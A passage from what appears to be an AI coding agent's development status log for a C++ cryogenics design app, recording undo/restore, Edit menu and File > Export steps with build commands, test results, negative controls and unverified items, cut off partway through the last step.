Scope taken: `edit_history.hpp` and `edit_history.cpp` (the physics key), `app_state.cpp` (`restoreFromHistory`: order and staleness), `app_state.hpp` (comments only: `RestoreReport::physicsChanged`, `undoEdit`, the list of derived writers), `edit_history_test.cpp` (test 6, the plate-first case, the mirror case, two 1B.1 assertions), and, under [F] ruling 32's carried item, `loadmap.cpp` (the cold plate mirror). Not taken: `window_app.cpp`, the Edit menu, the shell's reset of Plate Lab drafts and the transient run on `plateChanged` (1B.5).

What was built.

- `PhysicsKey physicsKey(nodes, edges, ambientT, ambientRelHumidity)` in `edit_history.hpp`: `graph_io::graphKey(nodes, edges, includePositions=false)` plus the two ambient doubles' bits. Both builds count in `EditHistoryStats::keyBuilds`.
- `restoreFromHistory` order: the physics key of the live state; the plate, when `samePlateAuthoring` says it changed, with today's sequence (`copyPlateAuthoring`, bodies cleared without a raw import, `rederivePlateImport`, the plate result, its provenance and the loop result reset, `applyLoadSources`); the graph, when its slice differs or the plate was restored (the mirror wrote the live cold plate, and the target's graph slice must win); ambient; workshop with its selection rule; the doc companion write-back; `settleWorkshopRoutes`, unchanged ([F] ruling 35, `regenerateAutoRoutes` false); then staleness once. `physicsChanged` is the key after the settle against the key before. When `plateChanged` or `physicsChanged`: `markPlateInputChanged()`, `invalidateGraphInputs()` and `cycleStale = (cycleResult != nullptr)`. Otherwise nothing is bumped. `RestoreReport` keeps its four fields and its place; `undoEdit` and `redoEdit` keep their signatures. The present-state refresh after the settle now runs when routes exist (the plate mirror's writes are overwritten by the graph restore, so it no longer needs one).
- The mirror (`loadmap.cpp`): `mirrorPlateTotalToLinkedColdPlate` replaces the two copies of the loop in `applyLoadSources` and `storeSourceBodies`. It writes the node data and does what `updateNodeData` does after the write (`cycleStale = true`, `++cycleInputRevision`, `markPlateInputChanged()`, the body of the private `invalidateGraphInputs`), without `markUserEdit`. Every headless output is unchanged: the only difference from before is the absent mark.

Assertions of 1B.1 changed (both in `testRestoreStaleness`, the only edits to an existing test).

- The move case. Old: `check(r.physicsChanged && s.cycleStale && s.cycleInputRevision > cycleRev, "stale: 1B.1 treats any graph change as physics (conservative until 1B.4)")`. New: `check(!r.physicsChanged && !r.plateChanged && !s.cycleStale && s.cycleInputRevision == cycleRev && s.plateInputRevision == plateRev, "stale: a layout-only undo is no physics change and bumps nothing (1B.4)")`, with `plateRev` re-read before the undo. Reason: the rule the old line pinned is the conservative one this step replaces.
- The ambient case. Old: `s.plateInputRevision == plateRev` and the message "advances only the cycle revision". New: `s.plateInputRevision > plateRev`, message "advances both input revisions once and marks stale (result exists)"; `cycleInputRevision == cycleRev + 1` is kept. Reason: the spec calls `markPlateInputChanged` and `invalidateGraphInputs` on every physics change, ambient included, where 1B.1 copied `setAmbient`'s cycle-only bump.
- The section comment above the test now states the 1B.4 rule. The data-edit and plate cases and test 3's `r.physicsChanged` pass unedited.

Commands and results.

- `ninja -C native/build/dev-linux-gcc -j 8`: no warnings. No file was added, so CMake did not re-run.
- `ctest --test-dir native/build/dev-linux-gcc -R 'app::edit_history$' --output-on-failure`: `100% tests passed, 0 tests failed out of 1`. `ctest -L app -j 8`: `100% tests passed, 0 tests failed out of 139`. `ctest -R 'plate_panel_model|plate_import|port_placement_model|loadmap|workshop' -j 8`: `100% tests passed, 0 tests failed out of 15`.
- Negative controls, each a temporary edit restored from a copy and never committed, run with `app_edit_history_test`:
  - (a) the 1B.1 rule (`physicsChanged || graphChanged || ambientChanged` deciding the bumps): `FAIL: stale: a layout-only undo is no physics change and bumps nothing (1B.4)`, `FAIL: test 6: the layout undo bumps no revision and leaves the cycle current`, `... leaves the plate result in place and current`, `... after run 2, cycleResult is R2 (a layout undo leaves a running solve alone)`, `... after run 3, cycleResult is R2 ...` (R2 never published), `... a result started before a physics undo is discarded on publish`, `... run 5 publishes across a layout redo`.
  - (b) no explicit bumps (`if (false && …)`): `FAIL: stale: a restored graph marks the cycle stale and advances both input revisions`, `FAIL: stale: a restored ambient advances both input revisions once ...`, `FAIL: test 6: the physics undo marks results stale and advances both input revisions`, `FAIL: test 6: a result started before a physics undo is discarded on publish`. Run 3's own check still passes without the bump, because the edit itself advanced the revision run 3 captured; run 4 (edit committed before the run starts) isolates the undo.
  - (c) 1B.3's order (plate restored after the settle, graph only when its slice differs): `FAIL: mirror: plate first, then graph: undo restores the pre-edit Q, not the restored loads' mirror`.
  - (d) the mirror through `updateNodeData` again: `FAIL: mirror: a load edit on a linked design leaves no mark`, `... the load edit is exactly one step with a plate label`, `... the undo reports the plate label ...`, `... redo returns the load and the mirrored Q`, `... a body edit on a linked design leaves no mark`, `... the body edit is exactly one more step with a plate label`.
- On commit `d260017`: `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane1 native`: `native build OK`, `100% tests passed, 0 tests failed out of 255`, `native ctest gate PASSED` (log `native-ctest-20261124-034833.log`). `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane1`: `wincross compile check PASSED` (log `wincross-20261124-034941.log`). `gates:web` not run: nothing under `src/`, `validation/`, `scripts/` or the package files changed. No golden, fixture or dump changed.

Acceptance tests.

- Test 6 (`testSolvesAfterLayoutAndPhysicsUndo`, settled Workshop fixture, `engineReady({})`): R1 published through `beginRunCycle` and `finishRunCycle`. Run 2 started; `moveNode demo1-txv`, commit ("Move TXV"), undo: the report is layout-only, neither revision moved, `cycleStale` false, the plate result (set current after R1) is the same pointer and still current; run 2 finishes and `cycleResult` is R2. Run 3 started; `updateNodeData demo1-cond` (UA + 25), commit ("Edit condenser"), undo: `physicsChanged`, `cycleStale` true, both revisions advanced; run 3 finishes and `cycleResult` is still R2 with `cycleStale` true. `plate.result` is the same pointer after both undos. Beyond the spec: run 4, started after a committed data edit, is discarded because of the undo alone; run 5, started between a move's undo and its redo, publishes.
- Plate-first order and the mirror (`testPlateLoadMirrorKeepsPlateLabel`): the fixture's cold plate is linked outside any transaction (Q 1000 W against a 400 W plate load). A load edit through `applyLoadSources` leaves no mark, mirrors Q, marks the cycle stale and advances the cycle revision as before, and commits one step labelled "Plate edit". Undo reports "Plate edit" with `plateChanged` and `physicsChanged` and returns Q 1000 W and the pre-edit graph key (the old order gave the restored loads' mirror, 400 W; control (c)); redo returns the edit. A body edit through `applySourceBodies` is one more "Plate edit" step whose undo removes the body and its share of Q. A direct `updateNodeData` on the cold plate is still "Edit cold plate".
- Test 10's tests (`app::geometry_document`, `app::app_state`, `cryostudio::plate_panel_model`, `cryostudio::plate_import`) and `app::loadmap` pass unedited.

Deviations from the spec and the task, recorded.

- The graph slice is also written back after any plate restore, not only when the graph slices differ: the plate goes first and its mirror writes the live cold plate, so the target's graph must overwrite it to reproduce the entry.
- `physicsChanged` is false for a plate-only restore that leaves Q alone, but the revisions advance and the cycle goes stale all the same, because the spec bumps when either flag is true.
- The settle is unchanged and can still advance the revisions itself through `setEdgeLine` when it rewrites a line. Such a rewrite changes a line, so it is a physics change by the key in every case the tests drive; a restore where the settle rewrites a line back to the value it had before the restore would bump with equal keys. Not reachable in the tests here; recorded, not worked around, because the task keeps the settle as it is.
- `mirrorPlateTotalToLinkedColdPlate` repeats the three statements of `updateNodeData` after its write, because `invalidateGraphInputs` is private and a new public AppState method would be an [F] header declaration. A future side effect added to `updateNodeData` must be added there too.
- `app_state.hpp` changes comments only (E17-F1 row 1B.4). `loadmap.hpp`'s STORE RULE comments still say "via updateNodeData"; the stale flag and the invalidation they describe are unchanged, the mark is not mentioned there, and the file is not this step's.

Not verified here.

- The window: not driven in a GUI. Until 1B.5 the shell does not read `plateChanged` and still opens the transaction every frame in every view (ruling 32).
- A Plate Lab panel that marks before calling `applyLoadSources` (none does today; 2B's port pick marks, but it does not mirror): its own label would win, which is the intended rule.
- The Windows battery and MSVC; wincross compiled the tree, nothing executed.

### 1B.5 — Shell integration (2026-11-24, branch `agent/e17/1b.5-shell-integration`, IN REVIEW)

Linux session, aarch64, GCC 13.3, `dev-linux-gcc`. Code commit `75c1316`; this entry is the docs-only commit after it. Review round 1: `75c1316` had also committed `native/imgui.ini` (ImGui's saved layout from the window smoke run, started from `native/`); a further commit restores it from `agent/e17/1b.4-restore-order`, so the step's diff no longer touches it. The scope list below is correct again. The native gate (255 of 255, log `native-ctest-20261124-062329.log`) and wincross were re-run on the tree after that commit, both passed.

Scope taken: `window_app.cpp` (the document transaction, the commit helper, the shortcuts, the Edit menu, the restore lambda, the notice, the Select Uniform pair, the notice's clear in the shell's replace hook), `ui/builder/builder_view_model.hpp` and `.cpp` (`builderEditRestored`), `ui/chrome_state.hpp` (two fields and a banner line), `ui/top_bar.cpp` (expire, measure, draw), `builder_view_model_test.cpp` (test 9), `edit_history_test.cpp` (the demo replace of test 8, the ruling-32 case and the two comments that deferred the demo replace), the E17-F1 row, this status row and the brief. Not taken: the README, PLAN-v2, CLAUDE.md and AGENTS.md (1B.6), File > Export (1C.5), Help (1D.2). No libs/app source or header changed.

What was built.

- `commitDocumentEditFlushed(ShellState&)` in window_app.cpp's anonymous namespace, beside `flushWorkshopWrites`: flushes when `hasPendingUserEdit()`, then `commitDocumentEdit()`. The frame-end commit (guard unchanged: no left button, no active item) and the Select Uniform pair use it; the restore lambda and its commit do not. `buildUi` opens the frame with `beginDocumentEdit()`. The shell calls no `*PlateEdit` method.
- Select Uniform: applies the mode and `markPlateInputChanged()` as before, commits through the helper, then `beginDocumentEdit()`. No mark: a plate change pushes on its own as "Plate edit".
- Shortcuts: `documentHistoryKeys` = not `session.busy()`, not `io.WantTextInput`, no active item, no left button held, in every view (the Plate Lab condition is gone). With Ctrl: Z undoes, Shift+Z redoes, Y redoes.
- Edit menu, between File and Simulate: `"Undo <label>###editUndo"` with `Ctrl+Z`, `"Redo <label>###editRedo"` with `Ctrl+Y`; the item reads `Undo` or `Redo` and is disabled when nothing can act. Enabled when the session is idle and `canUndo()` or `canRedo()`.
- `restoreDocumentHistory(bool redo)`: `flushWorkshopWrites`, `commitDocumentEdit`, return after `beginDocumentEdit` if `canUndo()` or `canRedo()` is false, `undoEdit` or `redoEdit` keeping the report, `ClearActiveID`, `workshopViewUnmounted`, `builderEditRestored`, on `plateChanged` only `plateLabViewUnmounted`, the viewport `directEdit`, `editor` and render key and `resetTransientForDesignLoad`, the notice when `report.view != st.app.view`, `beginDocumentEdit`. No `setView`, no `markDocumentSaved` or `markDocumentUnsaved`, no `modifiedRefreshDue`.
- `void builderEditRestored(BuilderUiState&, const cryo::app::AppState&)` in `cryostudio::ui`, after `builderViewUnmounted`: clears drag, `dragNodeId`, `dragGrabOffset`, `wire`, `lastPointerScreen`, `dragMoved`; clears `selectedEdgeId` only when no edge of `app.edges` has that id; `inspectorUnmounted`. Keeps `canvas.view`, `needFitView` and `canvasSizeScreen`. Writes nothing to the AppState.
- Notice: `ChromeState::undoNotice` (string) and `undoNoticeUntil` (double). Text `"Undid " + label + " in " + tabLabel` or `"Redid ..."`, deadline `ImGui::GetTime() + 4.0`. `drawTopBar` expires it, counts its width in `clusterWidth`, and draws it in `kAccent` before the `loadError` text. The shell's `afterDocumentReplaced` hook clears it beside `loadError`.

The ruling-32 fix, and where. `canUndo()` is true while the open transaction holds only a revision bump with equal values, and `undoLabel()` then names "Plate edit". It is fixed in the shell, in two places, and `app_state.cpp` is unchanged: (1) the restore lambda commits before it reads `canUndo()` or `canRedo()` and returns with no side effect when the answer is false; (2) the Edit menu, in a frame where its popup is open, no left button is held and `io.WantTextInput` is false, commits through the helper and calls `beginDocumentEdit()` before it reads `canUndo`, `canRedo`, `undoLabel` and `redoLabel`. No "no active item" term in the menu's guard, because a `PressedOnRelease` menu item is the active item in its release frame (`imgui_widgets.cpp`, `ButtonBehavior`). `canUndo()` itself keeps ruling 32's property for other callers; the new `app::edit_history` case pins it.

Contract literals for 1C.5, 1D.2 and 1D.3. Menu: `Undo`, `Redo` (disabled), `"Undo " + undoLabel()`, `"Redo " + redoLabel()`, ids `###editUndo` and `###editRedo`, shortcut texts `Ctrl+Z` and `Ctrl+Y`. Notice: `Undid <label> in <tab label>` and `Redid <label> in <tab label>`; tab labels come from `viewDescriptor(view).tabLabel`. The menu text is built at run time, so no source literal equals "Undo Delete condenser".

Marks, checked by reading. `applyPortPlacement` marks `portEditLabel(end)` at `port_placement_model.cpp:126` and changes the plate in the same frame; Plate Lab has no Workshop writeback, so the flush is a no-op and the frame-end commit pushes one step; a re-pick of the same box marks and bumps with no value change and pushes nothing (one of the canUndo cases). 1B.3's marks (`interaction.cpp`: Insert waypoint, Move tube route, Move <part>, Delete tube, Delete waypoint; `tube_inspector.cpp`: Change tube gauge and Delete tube) each fire in the frame of the release or key press, so that frame's commit closes one step, with the flush first. `cryostudio::port_placement_model` and `app::interaction` pass unedited.

Commands and results.

- `ctest --test-dir native/build/dev-linux-gcc -R 'app::edit_history|cryostudio::builder_view_model'`: `100% tests passed, 0 tests failed out of 2`.
- The brief's regex (edit_history, interaction, geometry_document, app_state, document_revision, builder_view_model, plate_panel_model, plate_import, port_placement_model, the window and workshop tests, gpu::window_lifecycle and gpu::workshop_bmp): `100% tests passed, 0 tests failed out of 21`.
- Window smoke, `DISPLAY=:1 native/build/dev-linux-gcc/apps/cryostudio/cryostudio --load-demo r290-chiller-1kw --ws-demo --frames 30`: `load-demo: staged 'r290-chiller-1kw' on the Builder view`, `ws-demo: staged the Workshop view`, `rendered 30 frames`, `shutdown clean`, exit 0. It drives the per-frame transaction and a Workshop mount, not the menu.
- Negative controls, each a temporary edit restored from a copy and never committed:
  - (a) `builderEditRestored` clears `selectedEdgeId` always: `FAIL: builderEditRestored keeps the selection of an edge that still exists`.
  - (b) `builderEditRestored` calls `builderViewUnmounted`: `FAIL: builderEditRestored keeps pan and zoom and requests no refit`, `FAIL: builderEditRestored keeps the canvas size`, `FAIL: builderEditRestored keeps the selection of an edge that still exists`, `FAIL: builderEditRestored with a surviving edge still keeps the view and clears the drag`.
  - (c) the ruling-32 case without the commit before the second begin: `FAIL: ruling 32: after commit and begin, canUndo is false and the label is empty`.
- On commit `75c1316`: `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane1 native`: `native build OK`, `100% tests passed, 0 tests failed out of 255`, `native ctest gate PASSED` (log `native-ctest-20261124-061726.log`); no retry was needed and `region_editor_model` did not fail. `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane1`: `wincross compile check PASSED` (log `wincross-20261124-061837.log`). `gates:web` not run: nothing under `src/`, `validation/`, `scripts/` or the package files changed.

Acceptance tests.

- Test 9 (`builderEditRestoredKeepsView`): on the r290-chiller-1kw demo graph, a state with a non-default pan and zoom, `needFitView` false, a wire, a Node drag, `dragMoved`, a pointer, a dangling `selectedEdgeId` and an inspector draft; after the call the view, `needFitView` and the canvas size are unchanged, the drag, wire, pointer and drafts are cleared, the dangling edge selection is cleared, and the AppState's revisions, `cycleStale` and `selectedNodeId` are unchanged. The second case keeps `demo1-e-comp-cond`.
- Test 8, the demo replace: after two committed edits and one undo (both directions exist), `newDesign(NativeQualifiedDefaults)`, `setGraph` with the demo's nodes and edges and `markDocumentSaved`, run with no transaction open and again inside an open one: the commit after returns false, `canUndo` and `canRedo` are false, both labels are empty, the serial differs, `documentDirty()` is false, and a begin and commit frame pushes nothing. The test emulates `openWindowDemo` (`window_startup.cpp`), which a libs/app test cannot link; `openWindowDemo` was checked by reading to make exactly those three calls.
- The ruling-32 case (`testCanUndoOpenTransactionProperty`, added to `run()`): open transaction plus `markPlateInputChanged` with no value change gives `canUndo()` true and `undoLabel()` "Plate edit"; the commit returns false; after begin `canUndo()` is false and the label empty; with a real step ("Move compressor") the open bump names "Plate edit" and, after commit and begin, the label is the real step again.
- Test 10's tests pass unedited (in the 21 and the 255).

Deviations from the spec and the brief, recorded.

- The spec's change table lists `window_app.cpp` as the home of the restore; the canUndo fix lives there too, as the brief directs, not in `app_state.cpp`.
- The notice text and tab-label source are the brief's choice; the spec says only that a notice appears. Redo shows a notice as well.
- Spec 2B.5's port-check block in `drawPlateLabView` is not on this branch; the Select Uniform lines are the only change near it, so the two merge without a conflict. Not merged here.

Not verified here.

- Acceptance test 11, the manual undo walk-through, not executed: it is written for `cryostudio.exe` and waits for the Windows session (ruling 27), or for a person here. Built app, under 10 minutes. 1) Demos, load r290-chiller-1kw, click Run. 2) In Builder, drag the condenser; the results are not stale. 3) Delete the evaporator, then edit the compressor displacement. 4) Press Ctrl+Z three times, opening the Edit menu before each: it reads "Undo Edit compressor", then "Undo Delete <evaporator noun>", then "Undo Move condenser". The drag's undo leaves results fresh, and the delete's undo marks them stale. 5) In Workshop, drag a waypoint, Ctrl+Z: the waypoint returns. 6) In Builder, wire onto an occupied port, open Workshop, return to Builder, Ctrl+Z: the old wire and its tube shape return. Then open Workshop and press Ctrl+Z on a Builder step: the notice appears in the top bar for about 4 s and the view stays Workshop. 7) In Plate Lab, change the power, Ctrl+Z, Ctrl+Y, then Ctrl+Shift+Z after another undo. 8) Save, delete a part, Save, Ctrl+Z, Save: the last saved file equals the first save byte for byte. Also: Ctrl+Z in a focused number field undoes the field's text only; Load Demo then Ctrl+Z leaves the Undo item disabled; Ctrl+Z with the mouse held mid-drag does nothing.
- Whether ImGui consumes Ctrl+Z while a main-menu popup is open (spec "Not verified").
- The Edit menu, the shortcuts, the restore lambda and the notice were never driven: the window has no headless harness for them, and the smoke run does not open the menu.
- Whether a Workshop part drag's gizmo release and the ImGui mouse state can fall in different frames (spec "Not verified").
- The Windows battery and MSVC (`/W4 /WX`); wincross compiled the tree, nothing executed.

### Wave 9 merge on Linux aarch64 (2026-11-24)

1B.4 and 1B.5 merged into `agent/e17-e18-integration` with 2A.1, 2A.2, 2A.3 and 2E.5 of E18. On the combined tree:

- `gates.sh native`: `100% tests passed, 0 tests failed out of 260` (log `native-ctest-20261124-065728.log`).
- `wincross.sh`: `wincross compile check PASSED`.
- The web gate was not run: no file under `src/`, `validation/`, `scripts/` or the package files changed.

`window_app.cpp` merged without a conflict (1B.5's transaction, Edit menu and restore beside 2B.5's port-check refresh). The 1B.5 branch carries one commit from the [F] read, `556c44b`, which the review did not see; this gate run covers it.

### 1C.5 — File > Export menu (2026-11-24, branch `agent/e17/1c.5-export-menu`, IN REVIEW)

Built in worktree `/home/jiachengliu/cryo-wt/lane1`, preset `dev-linux-gcc`, from `agent/e17-e18-integration` at `b8a6c6a`. Code commit `5be6bca`; this entry is the docs-only evidence commit on top of it. The brief `docs/specs/briefs/1C.5-export-menu.md` is committed with the step (ruling 15). No other unmerged change edits `window_app.cpp` that this session could see (the two status tables were read; only this lane's 1C.6 claim is open, and it touches the capture plumbing, not the File menu block).

What the step built:

- `ui/export_menu_model.{hpp,cpp}` (new, namespace `cryostudio::ui`, no ImGui, no clock, never changes the `AppState`). Names for 1C.6, 1D.3 and 2E.2:
  - `enum class ExportMenuItem { CycleStatePoints, CycleSummary, PlateSummary, PlateChannelMarch, PlateSources, TemperatureField, TransientMarch }` (1C.6 appends its two PNG members after `TransientMarch`).
  - `struct ExportTransientFacts { bool haveResult; bool resultOk; bool hasSamples; }`, `struct ExportMenuEntry { ExportMenuItem item; std::string label; bool enabled; std::string tooltip; bool separatorBefore; }`.
  - `std::vector<ExportMenuEntry> exportMenuEntries(const cryo::app::AppState&, const ExportTransientFacts&)`.
  - `std::string exportDefaultFileName(ExportMenuItem, const std::string& localDate)`.
  - `cryostudio::ExportStamp exportStampFor(const cryo::app::AppState&, ExportMenuItem, const std::optional<std::string>& inputHash, const std::string& exportedUtc)`. This is the one place the revision rule for cycle and plate `inputs_current` is decided (the two lines `app.cycleResult->ok && !app.cycleStale` and `app.plateResultCurrent()` / `app.plateLoopResultCurrent()`), so 2E.2 changes only there. For the transient item, or when the result the item exports is absent, it sets only identity, hash and `exported_utc`.
- Labels (no ellipsis; a separator precedes "Plate summary (CSV)" and "Transient march (CSV)"): `Cycle state points (CSV)`, `Cycle summary (CSV)`, `Plate summary (CSV)`, `Coolant channel march (CSV)`, `Per-source results (CSV)`, `Temperature field for ParaView (VTK)`, `Transient march (CSV)`.
- Default names for 2026-11-24: `cycle-state-points-2026-11-24.csv`, `cycle-summary-2026-11-24.csv`, `plate-summary-2026-11-24.csv`, `plate-channel-march-2026-11-24.csv`, `plate-sources-2026-11-24.csv`, `temperature-field-2026-11-24.vtk`, `transient-march-2026-11-24.csv` (the table id with `_` replaced by `-`; the local date).
- Enable rules: cycle items need `cycleResult` set and ok. Plate CSV items and the VTK need `plate.result` set and ok; when `plate.result` shares an owner with `plate.loopResult` (neither `owner_before` the other) the loop result must be ok too and the selected station must exist in it (a branch-major walk, the same lines as `plate_e2e_cli.cpp`). The transient item needs a result, ok, with a non-empty `timeS`. A stale result stays enabled (D-E17-8). A failed loop run publishes an error-shaped `loopResult` and an empty `plate.result` (`failRunPlateLoop`), so that case reads the loop-failed tooltip from the empty-result branch.
- Tooltips as built (enabled items carry none):
  - no cycle result: `No cycle result yet. Run the cycle first.`
  - failed cycle: `The last cycle run failed, so there is no result to export. Fix the reported problem and run the cycle again.`
  - no plate result: `No plate result yet. Run the plate simulation first.`
  - failed plate: `The last plate run failed, so there is no result to export. Fix the reported problem and run the plate simulation again.`
  - failed loop: `The last plate loop run failed, so there is no result to export. Fix the reported problem and run the loop again.`
  - station missing: `The selected loop station is not in the loop result. Select another station or run the loop again.`
  - no transient: `No transient march yet. Run a transient march first.`
  - failed march: `The last transient march failed, so there is no result to export. Fix the reported problem and run the march again.`
  - ok march without samples: `The transient march has no samples to export. Run the march again.`
- `window_app.cpp` (File menu block, the handlers it calls, one local-date helper, one UTC helper, one write helper, three includes): the disabled "Export" slot became `BeginMenu("Export", idle)`, which draws the model's entries (a disabled `MenuItem` per disabled entry, its tooltip through `IsItemHovered(ImGuiHoveredFlags_AllowWhenDisabled)`), computed only while the submenu is open. A click runs its handler inline. Handlers: `exportCycleTable`, `exportPlateTable`, `exportFieldVtk`, `exportTransientCsv`, dispatched by `runExportItem`. `exportTransientCsv` is the old `controller.exportCsv` lambda body moved unchanged into a named function; the lambda is now `[&st]() { exportTransientCsv(st); }`, so the button and the menu call one handler. `saveExportFile` opens `saveFileDialog` with the default name and `{CSV (comma-separated) *.csv | VTK (legacy binary) *.vtk}` plus `{All files (*.*) *.*}`; `writeExportBytes` opens a `std::filesystem::path` built from `std::u8string`, `std::ios::binary`, writes the bytes unchanged, closes and checks, with the transient handler's messages (`CSV export: cannot create <path>` and `cannot write <path>`; `VTK export: ...`), and clears `st.chrome.loadError` on success. `exportItemEnabled` re-asks the model, so a handler never writes for a disabled item. No handler touches `AppState` or the run ledger: an export makes no undo step and no dirty flag.
- `export_field_vtk.{hpp,cpp}` ([F] ruling 33): new pure `std::string fieldVtkTitle(const std::string& releaseLine, const ExportStamp&)`; the writer calls it with `releaseLine()`. Title rule: a current result is `<release line> <input_hash> units=m,C`, unchanged; a stale result adds ` inputs_current=false` at the end. At most 255 bytes: when longer, only the release line is shortened from its end, so the hash and both tokens stay whole; if the tail (hash and tokens) alone passes 255 bytes the old plain cut at 255 applies. The header comments that said the file carries no `inputs_current` and reads one stamp field are corrected.
- Tests. `tests/export_field_vtk_test.cpp`: the two determinism checks now differ in `exportedUtc` only (same bytes), each followed by one check that `inputsCurrent` false changes line 2 and nothing after it; a title block with a current and a stale title, the compiled release line, a 300-byte release line (255 bytes, tail whole, release line cut from its end) for current and stale and for the hash `unavailable`, the writer's line 2 equals `fieldVtkTitle(releaseLine(), stamp)`, and an oversize hash keeps the 255 cut. `tests/export_tables_test.cpp`, ctest `cryostudio::export_tables`: a new `viewModelChecks()` block run at the end of `main` (order and labels, separators, nothing published, ok cycle only, failed cycle, stale cycle, every cycle stamp field, plain plate ok, failed and stale, loop station stamps for flat indexes 2, 3 and 0 over a two-branch loop so the branch-major count is exercised, a stale loop, a station index the loop does not hold, a failed loop run, a not-ok loop with an aliased station, owner equivalence, the four transient states, the default names). No existing assertion changed apart from the two named determinism checks.
- `CMakeLists.txt`: `ui/export_menu_model.cpp` in the `cryostudio` sources (beside `ui/top_bar.cpp`) and in `cryostudio_export_tables_test`; the two comments updated. No new target and no new `add_test`. `plate_e2e_cli.cpp`: the comment above `exportPlateTables` only. `native/apps/cryostudio/README.md`: one File > Export paragraph after the Open Recent paragraph.

Stamp sources per item as built (the 1C.3 table above, which this mirrors):

| Item | engine_version | input_hash | inputs_current | mesh | station |
| --- | --- | --- | --- | --- | --- |
| Cycle state points, Cycle summary | `engineStamp(*app.cycleResult)` | `publishedFingerprint(app.cycleResult)` | `cycleResult->ok && !app.cycleStale` | `kStampMeshNone` | none |
| Plate summary, Coolant channel march, Per-source results, Temperature field (plain) | `engineStamp(*app.plate.result)` | `publishedFingerprint(app.plate.result)` | `app.plateResultCurrent()` | `meshDescriptor(*app.plate.result)` | none |
| the same four (loop station) | `engineStamp(*app.plate.loopResult, *app.plate.result)` | `publishedFingerprint(app.plate.result)`, which owner equivalence resolves to the loop run's entry | `app.plateLoopResultCurrent()` | `meshDescriptor(*app.plate.result)` | `<branch id>/<station id>` at `plate.loopStationSelected` |
| Transient march | `engineStamp(*run.result)` | `unavailable` | not the [QW-3] stale expression | `unavailable` | none (unchanged from 1C.2) |

A missing ledger entry writes `unavailable`. `exported_utc` is the UTC wall clock.

Why a menu file equals the CLI file for the same result. The builders and the writer are pure functions of the result and the stamp, and the menu calls the same ones the CLI calls: `cycleStatePointsCsv` and `cycleSummaryCsv` (mirrors `cycle_cli.cpp`'s `--export-dir` block), `plateSummaryCsv`, `plateChannelMarchCsv`, `plateSourcesCsv` with `resultPresentationProvenance` as a pointer, null when absent, and `temperatureFieldVtk` (these mirror `plate_e2e_cli.cpp`'s `exportPlateTables`), all with the default bom. `window_app.cpp` formats, quotes and converts nothing, and the write helper writes the bytes unchanged in binary mode. The stamp fields come from the 1C.3 sources, which `viewModelChecks()` checks field by field against the values computed directly in the test (`engineStamp`, `meshDescriptor`, `plateResultCurrent`, `plateLoopResultCurrent`, the station string). The `input_hash` is `publishedFingerprint`, the admission fingerprint the CLI also computes with `submissionFingerprint` on the same request. The only field that differs is `exported_utc` (wall clock against `--export-time`). For the VTK the only other difference is the `inputs_current=false` title token, which appears only for a stale result; the CLI never exports one because it exports right after the run. This is argued from the shared code and checked on the stamps; no menu file was written and compared with a CLI file, because no test can click the menu.

Changed sentences (the brief's text corrections, and one more):

- Spec 1C, "What the user gets". Old: "Every file starts with a stamp. A result whose inputs were edited after the run says inputs_current: false." New: "Every CSV file starts with a stamp, and a result whose inputs were edited after the run says inputs_current: false. The VTK file has one title line instead: the release line, the input hash and the units, plus inputs_current=false for such a result ([F] ruling 33)." The PNG bullet is unchanged.
- Draft `export-formats.md`, VTK section, Line 2. Old: "- Line 2: `<releaseLine()> <input_hash> units=m,C`, truncated to 255 bytes". New: "- Line 2: `<releaseLine()> <input_hash> units=m,C`, then ` inputs_current=false` when the result's inputs changed since the run (D-E17-8; a current result's line is unchanged). At most 255 bytes: when the title would be longer, only the release line is shortened, from its end, so the hash, the units token and the `inputs_current=false` token are always whole."
- Draft `export-formats.md`, "Rules for every CSV file", default file name bullet. Added at its end: "The window's File > Export uses the same rule for the VTK: `temperature-field-YYYY-MM-DD.vtk`."
- README: no sentence changed; one paragraph added. The `--export-dir` row, which says the VTK title "ends with the run's `input_hash` and `units=m,C`", stays as the brief directs; it is true of every CLI export, which is current.
- No other sentence in the spec, the draft or the README became untrue. The spec's line 3 summary ("the VTK title carries the release line and the input hash") is still true.

Commands and the output relied on (all on the committed code tree `5be6bca`):

- `cmake --preset dev-linux-gcc -DCMAKE_C_COMPILER_LAUNCHER=ccache -DCMAKE_CXX_COMPILER_LAUNCHER=ccache`, then `ninja -C native/build/dev-linux-gcc -j 8`: builds with `-Wall -Wextra -Werror`.
- `ctest --test-dir native/build/dev-linux-gcc -R 'cryostudio::(export_tables|export_field_vtk|export_stamp|export_e2e_plate|export_e2e_cycle|transient_results_model|window_async_controller|document_session)$|gpu::window_lifecycle$' --output-on-failure`: `100% tests passed, 0 tests failed out of 9`. `cryostudio::export_e2e_plate` passes unedited, so no CLI output changed.
- Window smoke, from the scratch directory `/tmp/claude-1000/-home-jiachengliu/e9e91850-8b21-486d-ad81-fdb6115caf12/scratchpad/smoke` (DISPLAY `:1`, llvmpipe): `cryostudio --demo-run r290-chiller-1kw --frames 60` printed `demo-run: Run fired`, `rendered 60 frames`, `shutdown clean`, exit 0. `imgui.ini` was written in the scratch directory and `git status` in the worktree shows none. The smoke builds the File menu every frame (including the Export submenu header) but does not open it.
- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane1 native`: `native build OK`, `100% tests passed, 0 tests failed out of 260`, `native ctest gate PASSED` (log `.gate-logs/native-ctest-20261124-072057.log`). No ccache `region_editor_model` failure occurred, so no second run was needed.
- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane1`: `wincross compile check PASSED`. Objects compiled for this step (found under `native/build/wincross`): `cryostudio.dir/window_app.cpp.obj` (with its `_WIN32` branches: `localtime_s`, `gmtime_s`, the Windows `saveFileDialog`), `cryostudio.dir/ui/export_menu_model.cpp.obj`, `cryostudio_export_tables_test.dir/ui/export_menu_model.cpp.obj` and `export_field_vtk.cpp.obj`. Nothing was executed.
- `gates:web`: not run; nothing under `src/`, `validation/`, `scripts/` or the package files changed.

Negative controls (each a temporary edit restored from a saved copy, diff-checked, never committed):

- (a) The model no longer checks `plate.result->ok`: `FAIL: plate failed: Plate summary (CSV) is disabled with a tooltip` (and the same for Coolant channel march, Per-source results and Temperature field), `FAIL: plate failed: tooltip: `, then `export_tables_test: 5 failure(s)`.
